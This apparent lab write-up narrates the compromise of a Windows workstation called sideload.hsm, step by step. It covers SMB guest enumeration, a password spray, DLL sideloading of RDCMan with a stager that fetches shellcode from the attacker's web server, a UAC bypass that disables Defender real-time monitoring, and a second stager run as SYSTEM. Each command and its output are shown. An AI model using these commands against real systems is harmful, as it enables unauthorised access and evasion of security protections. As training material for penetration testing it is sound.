# Objective
As a member of the Red Team, your objective is to establish initial access by compromising a critical Windows workstation. While this machine is currently in a workgroup and not domain-joined, it serves as a strategic pivot point. Successfully gaining a foothold here is essential for the team to advance laterally and achieve the engagement's primary objectives.

# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn 10.0.26.97 -vv

Completed Connect Scan at 17:23, 127.55s elapsed (65535 total ports)
Nmap scan report for 10.0.26.97
Host is up, received user-set (0.094s latency).
Scanned at 2026-12-31 17:21:37 GMT for 127s
Not shown: 65531 filtered tcp ports (no-response)
PORT     STATE SERVICE       REASON
135/tcp  open  msrpc         syn-ack
139/tcp  open  netbios-ssn   syn-ack
445/tcp  open  microsoft-ds  syn-ack
3389/tcp open  ms-wbt-server syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 128.08 seconds
```

## Nmap
```python
❯❯❯ nmap -p 135,139,445,3389 -A --min-rate=1000 -sT -Pn sideload.hsm 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-31 17:24 +0000
Nmap scan report for sideload.hsm (10.0.26.97)
Host is up (0.095s latency).
rDNS record for 10.0.26.97: EC2AMAZ-KQH42LS.EC2AMAZ-KQH42LS

PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc?
139/tcp  open  netbios-ssn?
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=EC2AMAZ-KQH42LS
| Not valid before: 2026-12-30T17:19:44
|_Not valid after:  2027-07-01T17:19:44
|_ssl-date: TLS randomness does not represent time
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port139-TCP:V=7.993%I=7%D=12/31%Time=6B368FD0%P=x86_64-pc-linux-gnu%r(G
SF:etRequest,5,"\x83\0\0\x01\x8f");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

# Host file setup

```python
❯❯❯ sudo /home/kali/.local/bin/nxc smb 10.0.26.97 --generate-hosts-file /etc/hosts
[sudo] password for kali: 
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:EC2AMAZ-KQH42LS) (domain:EC2AMAZ-KQH42LS) (signing:False) (SMBv1:False)
```

There is no SMB signing here

# SMB (445)

No null authentication

The guest account is enabled

```python
❯❯❯ nxc smb sideload.hsm -u 'Guest' -p '' 
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:EC2AMAZ-KQH42LS) (domain:EC2AMAZ-KQH42LS) (signing:False) (SMBv1:False)
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [+] EC2AMAZ-KQH42LS\Guest:
```

I can use this to enumerate

## Shares
```python
❯❯❯ nxc smb sideload.hsm -u 'Guest' -p '' --shares
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:EC2AMAZ-KQH42LS) (domain:EC2AMAZ-KQH42LS) (signing:False) (SMBv1:False)
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [+] EC2AMAZ-KQH42LS\Guest: 
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [*] Enumerated shares
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  Share           Permissions     Type       Remark
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  -----           -----------     ----       ------
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  C$                              DISKTREE   Default share
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  IPC$            READ            IPC        Remote IPC
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  IT              READ            DISKTREE   
```

Read access on `IT`

## Users
```python
❯❯❯ nxc smb sideload.hsm -u 'Guest' -p '' --rid-brute 20000 | grep SidTypeUser | cut -d '\' -f 2 | cut -d ' ' -f 1 | tee users.txt
Administrator
Guest
DefaultAccount
WDAGUtilityAccount
jade.moreno
lewis.hopkins
```

# `IT` share

```python
❯❯❯ smbclient //sideload.hsm/IT -U 'Guest'%''                
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Jan 12 03:36:47 2026
  ..                                DHS        0  Fri Jan  9 20:05:55 2026
  Eula.txt                            A     7490  Wed Jan  7 20:28:49 2026
  notes.txt                           A       72  Mon Jan 12 01:46:30 2026
  Penetration Test Results.pdf        A   100504  Wed Apr  1 20:14:54 2026
  RDCMan.exe                          A 68646272  Wed Jan  7 20:28:49 2026

		7731967 blocks of size 4096. 184845 blocks available
smb: \> 
```

```python
smb: \> prompt off
smb: \> recurse on
smb: \> mget *
getting file \Eula.txt of size 7490 as Eula.txt (13.5 KiloBytes/sec) (average 13.5 KiloBytes/sec)
getting file \notes.txt of size 72 as notes.txt (0.2 KiloBytes/sec) (average 7.9 KiloBytes/sec)
getting file \Penetration Test Results.pdf of size 100504 as Penetration Test Results.pdf (96.5 KiloBytes/sec) (average 54.2 KiloBytes/sec)
getting file \RDCMan.exe of size 68646272 as RDCMan.exe (8131.7 KiloBytes/sec) (average 6589.1 KiloBytes/sec)
```

Ill download all the files here

There is nothing interesting in the eula

RDCMan is a windows sysinternal, there would be no point in reverse engineering it

```python
❯❯❯ cat notes.txt  
Remote into the computers of Finance department to fix serial key issues
```

This is a note that probably goes along with RDCMan, but without creds i dont see how i can do anything with it yet

![](Pasted%20image%2020261231173323.png)

The pdf file is interesting, only two of these findings are interesting however, the other three apply to a domain joined scenario and this machine currently isnt

A weak password policy may be hinting at a password spray attack

# Password spray leads to user compromise

```python
❯❯❯ cat passwords.txt 
winter2026!
winter2026
Winter2026!
Winter2026
summer2026!
summer2026
Summmer2026!
Summer2026
fall2026!
fall2026
Fall2026!
Fall2026
spring2026!
spring2026
Spring2026!
Spring2026
```

Ill grab some of the weak passwords, according to the PDF there is no account lockout, so i dont need to worry about the amount of attempts

```python
❯❯❯ nxc smb sideload.hsm -u users.txt -p passwords.txt --continue-on-success

SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [+] EC2AMAZ-KQH42LS\jade.moreno:Winter2026 
```

I have compromised `jade.moreno`

# Access as `jade.moreno`

```python
❯❯❯ nxc smb sideload.hsm -u jade.moreno -p 'Winter2026' --shares
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:EC2AMAZ-KQH42LS) (domain:EC2AMAZ-KQH42LS) (signing:False) (SMBv1:False)
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [+] EC2AMAZ-KQH42LS\jade.moreno:Winter2026 
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  [*] Enumerated shares
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  Share           Permissions     Type       Remark
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  -----           -----------     ----       ------
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  C$                              DISKTREE   Default share
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  IPC$            READ            IPC        Remote IPC
SMB         10.0.26.97      445    EC2AMAZ-KQH42LS  IT              READ,WRITE      DISKTREE  
```

I have write on `IT` with this user

# DLL Sideloading

If RDCMan is being executed from the share specifically i can exploit the DLL search order by writing my own DLL to the share

To save running procmon on a windows VM, ill research loaded DLLs when this process starts

I can also get AI to pull the list for me:

![](Pasted%20image%2020261231180936.png)

![](Pasted%20image%2020261231180946.png)

![](Pasted%20image%2020261231180956.png)

I will target `DWrite.dll` since this is also not a known DLL so it wont load the legit one from the cache

So to do this ill spin up Adaptix C2 and get a listener started, then ill generate some shellcode

I have generate `http.x64.exe` which is my shellcode and the final stage

```python
❯❯❯ python3 -m http.server 80   
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

Ill start the web server

```python
❯❯❯ python3 gen_loader.py -u http://10.200.154.169/http.x64.bin -t dll -o DWrite.dll -e DWriteCreateFactory@1
```

Ill run my custom loader script, with a proxy export

```python
❯❯❯ smbclient //sideload.hsm/IT -U 'jade.moreno'%'Winter2026'
Try "help" to get a list of possible commands.
smb: \> put DWrite.dll 
putting file DWrite.dll as \DWrite.dll (1.9 kB/s) (average 1.9 kB/s)
smb: \> ls
  .                                   D        0  Thu Dec 31 22:35:56 2026
  ..                                DHS        0  Fri Jan  9 20:05:55 2026
  DWrite.dll                          A    14848  Thu Dec 31 22:35:56 2026
  Eula.txt                            A     7490  Wed Jan  7 20:28:49 2026
  notes.txt                           A       72  Mon Jan 12 01:46:30 2026
  Penetration Test Results.pdf        A   100504  Wed Apr  1 20:14:54 2026
  RDCMan.exe                          A 68646272  Wed Jan  7 20:28:49 2026

		7731967 blocks of size 4096. 1470700 blocks available
smb: \> 
```

Ill plant the dll stager

```python
❯❯❯ python3 -m http.server 80   
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.0.26.97 - - [31/Dec/2026 22:36:51] "GET /http.x64.bin HTTP/1.1" 200 -
```

Then after a minute i get a request to my server that pulls the shellcode

![](Pasted%20image%2020261231224212.png)

```python
+-------------------------------------------------------------------------------------+

[31/12 22:41:34] ethan [5807aca1] beacon > getuid
[31/12 22:41:34] [*] Task: get username of current token
[31/12 22:41:38] [*] Agent called server, sent [12 bytes]
[31/12 22:41:38] [+] You are 'EC2AMAZ-KQH42LS\lewis.hopkins'

+--- Task [5807aca1] closed ----------------------------------------------------------+
```

I now have a beacon as this user

# Beacon as administrator

```python
+--- Task [9ee6eb66] closed ----------------------------------------------------------+

[31/12 22:45:34] ethan [d84af3c5] beacon > whoami
[31/12 22:45:34] [*] BOF implementation: whoami /all
[31/12 22:45:37] [*] Agent called server, sent [6.56 Kb]
[31/12 22:45:37] [+] BOF output

UserName		SID
====================== ====================================
EC2AMAZ-KQH42LS\lewis.hopkins	S-1-5-21-1147815528-3029576783-508875911-1002


GROUP INFORMATION                                 Type                     SID                                          Attributes               
================================================= ===================== ============================================= ==================================================
EC2AMAZ-KQH42LS\None                              Group                    S-1-5-21-1147815528-3029576783-508875911-513  Mandatory group, Enabled by default, Enabled group, 
Everyone                                          Well-known group         S-1-1-0                                       Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\Local account and member of Administrators groupWell-known group         S-1-5-114                                     
BUILTIN\Administrators                            Alias                    S-1-5-32-544                                  
BUILTIN\Users                                     Alias                    S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\INTERACTIVE                          Well-known group         S-1-5-4                                       Mandatory group, Enabled by default, Enabled group, 
CONSOLE LOGON                                     Well-known group         S-1-2-1                                       Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\Authenticated Users                  Well-known group         S-1-5-11                                      Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\This Organization                    Well-known group         S-1-5-15                                      Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\Local account                        Well-known group         S-1-5-113                                     Mandatory group, Enabled by default, Enabled group, 
LOCAL                                             Well-known group         S-1-2-0                                       Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\NTLM Authentication                  Well-known group         S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group, 
Mandatory Label\Medium Mandatory Level            Label                    S-1-16-8192                                   Mandatory group, Enabled by default, Enabled group, 


Privilege Name                Description                                       State                         
============================= ================================================= ===========================
SeChangeNotifyPrivilege       Bypass traverse checking                          Enabled                       
SeIncreaseWorkingSetPrivilege Increase a process working set                    Disabled
[31/12 22:45:37] [+] BOF finished

+--- Task [d84af3c5] closed ----------------------------------------------------------+
```

Looks like this user is in the administrators group!

```python
+-------------------------------------------------------------------------------------+

[31/12 22:48:12] ethan [8bd702db] beacon > privcheck uacstatus
[31/12 22:48:12] [*] Task: Checks UAC Status
[31/12 22:48:16] [*] Agent called server, sent [4.48 Kb]
[31/12 22:48:16] [+] BOF output
[UACSTATUS] UAC Enabled (EnableLUA): Yes
[UACSTATUS] ConsentPromptBehaviorAdmin: 2 (Prompt for consent on secure desktop)
[UACSTATUS] PromptOnSecureDesktop: Yes
[UACSTATUS] Integrity Level: Medium
[UACSTATUS] Local Admin Group Member: Yes
[UACSTATUS] User is local admin but NOT elevated (UAC filtered token)
[UACSTATUS] UAC bypass may be possible
[31/12 22:48:16] [+] BOF finished

+--- Task [8bd702db] closed ----------------------------------------------------------+
```

I am running with a UAC filtered token

```python
+--- Task [e3ed12f1] closed ----------------------------------------------------------+

[31/12 23:54:30] ethan [4dbd4501] beacon > uacbybass sspi "powershell -c Set-MpPreference -DisableRealtimeMonitoring $true"
[31/12 23:54:30] [*] Task: UAC Bypass (SSPI Datagram Contexts)
[31/12 23:54:35] [*] Agent called server, sent [10.15 Kb]
[31/12 23:54:35] [+] BOF output

	SspiUacBypass - Bypassing UAC with SSPI Datagram Contexts
	by @splinter_code
Forging a token from a fake Network Authentication through Datagram Contexts
Network Authentication token forged correctly, handle --> 0x8bc
Forged Token Session ID set to 0. Older Win version detected, lsasrv!LsapApplyLoopbackSessionId probably not present here...
Bypass Success! Now impersonating the forged token... Loopback network auth should be seen as elevated now
Invoking CreateSvcRpc (by @x86matthew)
Connecting to \\127.0.0.1\pipe\ntsvcs RPC pipe
Opening service manager...
Creating temporary service...
Executing 'powershell -c Set-MpPreference -DisableRealtimeMonitoring $true' as SYSTEM user...
Deleting temporary service...
Finished
[31/12 23:54:35] [+] BOF finished

+--- Task [4dbd4501] closed ----------------------------------------------------------+
```

I can use `uacbypass` BOF to disable defender

```python
❯❯❯ python3 gen_loader.py -u http://10.200.154.169/http.x64.bin -t exe -o updater.exe --stealth
```

Ill then generate another stager, this time an EXE

```python
❯❯❯ smbclient //sideload.hsm/IT -U 'jade.moreno'%'Winter2026'
Try "help" to get a list of possible commands.
smb: \> put updater.exe 
putting file updater.exe as \updater.exe (38.7 kB/s) (average 38.7 kB/s)
smb: \> ls
  .                                   D        0  Thu Dec 31 23:56:45 2026
  ..                                DHS        0  Fri Jan  9 20:05:55 2026
  bcrypt.dll                          A   175813  Thu Dec 31 21:16:32 2026
  DWord.dll                           A    14336  Thu Dec 31 21:57:24 2026
  DWrite.dll                          A    14848  Thu Dec 31 22:35:56 2026
  Eula.txt                            A     7490  Wed Jan  7 20:28:49 2026
  notes.txt                           A       72  Mon Jan 12 01:46:30 2026
  Penetration Test Results.pdf        A   100504  Wed Apr  1 20:14:54 2026
  RDCMan.exe                          A 68646272  Wed Jan  7 20:28:49 2026
  updater.exe                         A    16896  Thu Dec 31 23:56:45 2026

		7731967 blocks of size 4096. 1469223 blocks available
smb: \> 
```

Then ill upload it to the system through SMB

```python
+--- Task [4dbd4501] closed ----------------------------------------------------------+

[31/12 23:56:53] ethan [24974dde] beacon > uacbybass sspi "C:\\IT\\updater.exe"
[31/12 23:56:53] [*] Task: UAC Bypass (SSPI Datagram Contexts)
[31/12 23:56:55] [*] Agent called server, sent [10.10 Kb]
[31/12 23:56:55] [+] BOF output

	SspiUacBypass - Bypassing UAC with SSPI Datagram Contexts
	by @splinter_code
Forging a token from a fake Network Authentication through Datagram Contexts
Network Authentication token forged correctly, handle --> 0x8a0
Forged Token Session ID set to 0. Older Win version detected, lsasrv!LsapApplyLoopbackSessionId probably not present here...
Bypass Success! Now impersonating the forged token... Loopback network auth should be seen as elevated now
Invoking CreateSvcRpc (by @x86matthew)
Connecting to \\127.0.0.1\pipe\ntsvcs RPC pipe
Opening service manager...
Creating temporary service...
Executing 'C:\\IT\\updater.exe' as SYSTEM user...
Deleting temporary service...
Finished
[31/12 23:56:55] [+] BOF finished

+--- Task [24974dde] closed ----------------------------------------------------------+
```

Then ill run the stager

![](Pasted%20image%2020261231235910.png)

```python
[31/12 23:59:21] ethan [77024540] beacon > getuid
[31/12 23:59:21] [*] Task: get username of current token
[31/12 23:59:22] [*] Agent called server, sent [12 bytes]
[31/12 23:59:23] [+] You are 'NT AUTHORITY\SYSTEM' (elevated)

+--- Task [77024540] closed ----------------------------------------------------------+

[31/12 23:59:26] ethan [bc8bad4f] beacon > whoami
[31/12 23:59:26] [*] BOF implementation: whoami /all
[31/12 23:59:29] [*] Agent called server, sent [6.56 Kb]
[31/12 23:59:29] [+] BOF output

UserName		SID
====================== ====================================
WORKGROUP\EC2AMAZ-KQH42LS$	S-1-5-18


GROUP INFORMATION                                 Type                     SID                                          Attributes               
================================================= ===================== ============================================= ==================================================
BUILTIN\Administrators                            Alias                    S-1-5-32-544                                  Enabled by default, Enabled group, Group owner, 
Everyone                                          Well-known group         S-1-1-0                                       Mandatory group, Enabled by default, Enabled group, 
NT AUTHORITY\Authenticated Users                  Well-known group         S-1-5-11                                      Mandatory group, Enabled by default, Enabled group, 
Mandatory Label\System Mandatory Level            Label                    S-1-16-16384                                  Mandatory group, Enabled by default, Enabled group, 


Privilege Name                Description                                       State                         
============================= ================================================= ===========================
SeAssignPrimaryTokenPrivilege Replace a process level token                     Disabled                      
SeLockMemoryPrivilege         Lock pages in memory                              Enabled                       
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process                Disabled                      
SeTcbPrivilege                Act as part of the operating system               Enabled                       
SeSecurityPrivilege           Manage auditing and security log                  Disabled                      
SeTakeOwnershipPrivilege      Take ownership of files or other objects          Disabled                      
SeLoadDriverPrivilege         Load and unload device drivers                    Disabled                      
SeSystemProfilePrivilege      Profile system performance                        Enabled                       
SeSystemtimePrivilege         Change the system time                            Disabled                      
SeProfileSingleProcessPrivilegeProfile single process                            Enabled                       
SeIncreaseBasePriorityPrivilegeIncrease scheduling priority                      Enabled                       
SeCreatePagefilePrivilege     Create a pagefile                                 Enabled                       
SeCreatePermanentPrivilege    Create permanent shared objects                   Enabled                       
SeBackupPrivilege             Back up files and directories                     Disabled                      
SeRestorePrivilege            Restore files and directories                     Disabled                      
SeShutdownPrivilege           Shut down the system                              Disabled                      
SeDebugPrivilege              Debug programs                                    Enabled                       
SeAuditPrivilege              Generate security audits                          Enabled                       
SeSystemEnvironmentPrivilege  Modify firmware environment values                Disabled                      
SeChangeNotifyPrivilege       Bypass traverse checking                          Enabled                       
SeUndockPrivilege             Remove computer from docking station              Disabled                      
SeManageVolumePrivilege       Perform volume maintenance tasks                  Disabled                      
SeImpersonatePrivilege        Impersonate a client after authentication         Enabled                       
SeCreateGlobalPrivilege       Create global objects                             Enabled                       
SeIncreaseWorkingSetPrivilege Increase a process working set                    Enabled                       
SeTimeZonePrivilege           Change the time zone                              Enabled                       
SeCreateSymbolicLinkPrivilege Create symbolic links                             Enabled                       
SeDelegateSessionUserImpersonatePrivilegeObtain an impersonation token for another user in the same sessionEnabled
[31/12 23:59:29] [+] BOF finished

+--- Task [bc8bad4f] closed ----------------------------------------------------------+
```

I am now running as SYSTEM 

